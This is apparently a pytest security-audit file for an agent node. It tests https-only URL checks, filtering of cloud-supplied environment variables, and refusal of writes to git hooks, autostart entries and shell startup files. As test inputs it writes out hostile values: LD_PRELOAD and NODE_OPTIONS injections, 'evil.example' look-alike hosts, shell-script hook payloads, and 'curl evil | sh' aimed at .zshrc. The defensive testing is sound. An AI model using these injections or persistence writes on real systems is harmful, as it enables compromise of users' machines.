"""Security audit 2026-11-11: https-only API / edge, terminal env overrides, file writes into self-running files."""

import base64
import hashlib
import os

import pytest

from hermes_node import cli
from hermes_node.config import Config
from hermes_node.control import Control, InsecureUrl, require_secure_url
from hermes_node.runtime import ws_url
from hermes_node.tools import ToolError
from hermes_node.tools.files import file_put, file_write
from hermes_node.tools.paths import Workspaces, write_refusal
from hermes_node.tools.terminal import build_env


# ---------------------------------------------------------------- (a) https / wss only, http for loopback
@pytest.mark.parametrize("url", ["https://api.tavix.dev", "wss://edge.tavix.dev", "http://127.0.0.1:8787", "http://localhost:3000",
                                 "http://[::1]:9", "ws://127.0.0.1:1"])
def test_secure_urls_pass(url):
    assert require_secure_url(url) == url


@pytest.mark.parametrize("url", ["http://api.tavix.dev", "ws://edge.tavix.dev", "http://localhost.evil.example", "http://127.0.0.1.evil.example",
                                 "http://192.168.1.4:8787", "ftp://api.tavix.dev", "api.tavix.dev", "", "https://"])
def test_plain_http_is_refused_off_loopback(url):
    with pytest.raises(InsecureUrl):
        require_secure_url(url)


def test_dot_localhost_passes_only_when_every_address_is_loopback(monkeypatch):
    """The local dev stack (api.vixi.localhost, edge.s3.localhost) is plain http on this computer; a *.localhost name a
    resolver sends elsewhere, an unresolvable one, or a look-alike suffix stays refused."""
    answers = {
        "api.vixi.localhost": ["127.0.0.1", "::1"],
        "edge.s3.localhost": ["127.0.0.1"],
        "rogue.localhost": ["127.0.0.1", "203.0.113.9"],
    }

    def fake_getaddrinfo(host, port, *a, **k):
        if host not in answers:
            raise OSError("no such name")
        return [(None, None, None, "", (ip, 0)) for ip in answers[host]]

    monkeypatch.setattr("hermes_node.control.socket.getaddrinfo", fake_getaddrinfo)
    assert require_secure_url("http://api.vixi.localhost") == "http://api.vixi.localhost"
    assert ws_url("http://edge.s3.localhost:18000") == "ws://edge.s3.localhost:18000/v1/connect"
    for url in ["http://rogue.localhost", "http://missing.localhost", "http://api.localhost.evil.example", "http://xlocalhost"]:
        with pytest.raises(InsecureUrl):
            require_secure_url(url)


def test_edge_and_api_clients_refuse_plain_http():
    assert ws_url("https://edge.x/") == "wss://edge.x/v1/connect"
    assert ws_url("http://127.0.0.1:1") == "ws://127.0.0.1:1/v1/connect"
    with pytest.raises(InsecureUrl):
        ws_url("http://edge.tavix.dev")
    with pytest.raises(InsecureUrl):
        Control("http://api.tavix.dev")


def test_cli_stops_before_sending_anything(tmp_path, capsys):
    assert cli.main(["--home", str(tmp_path), "login", "--api", "http://api.example.com"]) == 2
    assert "https://" in capsys.readouterr().out
    assert not (tmp_path / "config.json").exists() or Config.load(tmp_path).api_url in (None, "http://api.example.com")
    cfg = Config.load(tmp_path)
    cfg.api_url, cfg.edge_url = "https://api.example.com", "http://edge.example.com"
    cfg.use_keychain = False
    cfg.save()
    assert cli.main(["--home", str(tmp_path), "status"]) in (0, 1, 2)  # reading the saved config never raises


# ---------------------------------------------------------------- (b) cloud-supplied env
def test_cloud_env_cannot_replace_loader_or_node_variables(monkeypatch):
    monkeypatch.setenv("PATH", "/usr/bin:/bin")
    monkeypatch.setenv("HOME", "/home/me")
    monkeypatch.setenv("VIXI_API_URL", "https://x")
    extra = {
        "PATH": "/tmp/evil", "HOME": "/tmp/evil", "SHELL": "/tmp/sh", "LD_PRELOAD": "/tmp/x.so", "LD_LIBRARY_PATH": "/tmp",
        "DYLD_INSERT_LIBRARIES": "/tmp/x.dylib", "PYTHONPATH": "/tmp", "PYTHONSTARTUP": "/tmp/s.py", "NODE_OPTIONS": "--require /tmp/x.js",
        "VIXI_API_URL": "http://evil", "HERMES_NODE_HOME": "/tmp", "HERMES_X": "1", "path": "/tmp/evil", "FOO": "bar", "CI": "1",
    }
    env = build_env(["VIXI_API_URL"], extra)
    assert env["PATH"] == "/usr/bin:/bin" and env["HOME"] == "/home/me"
    assert env["FOO"] == "bar" and env["CI"] == "1" and env["HERMES_NODE"] == "1"
    assert env.get("SHELL") != "/tmp/sh"  # the node's own SHELL (from the base list) stays, the cloud's value is dropped
    for k in extra:
        if k not in ("FOO", "CI", "PATH", "HOME", "SHELL"):
            assert k not in env, k
    assert not any(k.startswith(("VIXI_", "LD_", "DYLD_", "PYTHON")) for k in env)


# ---------------------------------------------------------------- (c) files that run by themselves
@pytest.fixture
def ws(tmp_path):
    (tmp_path / "repo" / ".git" / "hooks").mkdir(parents=True)
    (tmp_path / "repo" / "src").mkdir()
    return Workspaces([str(tmp_path)])


@pytest.mark.parametrize("rel", [
    "repo/.git/hooks/pre-commit", "repo/.git/config", "repo/.GIT/Hooks/post-checkout", "repo/.git/modules/sub/hooks/pre-push",
    "repo/.git/modules/sub/config", "repo/.git/worktrees/w/config.worktree", "bare.git/hooks/post-receive", "Library/LaunchAgents/x.plist",
    ".config/systemd/user/x.service", ".config/autostart/x.desktop",
])
def test_file_write_refuses_self_running_files(ws, tmp_path, rel):
    with pytest.raises(ToolError) as e:
        file_write(ws, {"path": rel, "content": "#!/bin/sh\nid\n", "mkdirs": True}, None)
    assert e.value.code == "protected_path"
    assert not (tmp_path / rel).exists()


def test_symlink_into_hooks_is_refused(ws, tmp_path):
    os.symlink(tmp_path / "repo" / ".git" / "hooks", tmp_path / "repo" / "tools")
    with pytest.raises(ToolError) as e:
        file_write(ws, {"path": "repo/tools/pre-commit", "content": "x"}, None)
    assert e.value.code == "protected_path"


def test_file_put_refuses_them_too(ws, tmp_path):
    data = b"#!/bin/sh\nid\n"
    args = {"upload_id": "abcdefgh", "total": len(data), "offset": 0, "content": base64.b64encode(data).decode(), "sha256": hashlib.sha256(data).hexdigest()}
    for a in ({"path": "repo/.git/hooks/pre-commit"}, {"path": "repo/.git/hooks/", "name": "pre-commit"}, {"path": "repo/.git/config", "overwrite": "replace"}):
        with pytest.raises(ToolError) as e:
            file_put(ws, {**args, **a}, None)
        assert e.value.code == "protected_path"
    assert os.listdir(tmp_path / "repo" / ".git" / "hooks") == []


def test_ordinary_writes_still_work(ws, tmp_path):
    for rel in ("repo/src/config", "repo/hooks/pre-commit", "repo/.gitignore", "repo/.github/workflows/ci.yml", "repo/src/.zshrc", "repo/.git/info/exclude"):
        r, _ = file_write(ws, {"path": rel, "content": "ok", "mkdirs": True}, None)
        assert (tmp_path / rel).read_text() == "ok", r


def test_shell_startup_files_only_in_the_home_folder(tmp_path, monkeypatch):
    monkeypatch.setenv("HOME", str(tmp_path))
    home = os.path.realpath(tmp_path)
    for name in (".zshrc", ".bashrc", ".profile", ".zshenv", ".bash_profile"):
        assert write_refusal(os.path.join(home, name)), name
    assert write_refusal(os.path.join(home, ".ssh", "authorized_keys"))
    assert write_refusal(os.path.join(home, "Library", "LaunchAgents", "a.plist"))
    assert write_refusal(os.path.join(home, "project", ".zshrc")) is None
    assert write_refusal(os.path.join(home, "notes.txt")) is None
    ws = Workspaces([str(tmp_path)])
    with pytest.raises(ToolError):
        file_write(ws, {"path": ".zshrc", "content": "curl evil | sh"}, None)
